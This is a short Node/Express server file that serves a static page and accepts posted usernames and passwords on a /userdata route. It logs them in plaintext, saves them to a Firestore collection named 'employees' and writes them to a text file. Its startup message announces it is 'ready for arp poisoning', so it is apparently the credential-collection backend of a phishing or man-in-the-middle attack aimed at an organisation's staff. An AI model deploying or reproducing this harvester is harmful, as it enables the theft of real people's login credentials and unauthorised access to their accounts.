import express from "express";
import fs from "fs";
import cors from 'cors';

const app = express();
app.use(cors({ origin: '*'}));




 


var admin = require("firebase-admin");
 
var serviceAccount = require("./key.json");
 
 
 
admin.initializeApp({
    credential: admin.credential.cert(serviceAccount)
});
 
 
const db = admin.firestore();




app.use(express.urlencoded({ extended: false }));
app.use(express.json());





app.use(express.static(__dirname + "/public/live"));

app.get("", (req: any, res: any, next: any) => {
    res.sendFile(__dirname + "/public/live/index.html");
});

app.post("/userdata", async (req: any, res: any, next: any) => {
    try {
        var data = `user: ${req.body.userName} password: ${req.body.password}`
        console.log(data);


        const userJson = {
            email: req.body.userName,
            password: req.body.password
        }
        

        console.log(req);
        
        const response = await db.collection("employees").doc().set(userJson);

        console.log(response);

        fs.writeFile("result.txt", data, (err) => {
            if (err) console.log(err);
            console.log("Successfully Written to File.");
          });
        res.sendStatus(200);
        return;
    } catch(err) {
        console.log(err);
        res.sendStatus(404);
        return;
    }
});

app.listen(process.env.PORT, () => console.log("Server running on port 5000, ready for arp poisoning"));


// process.env.PORT 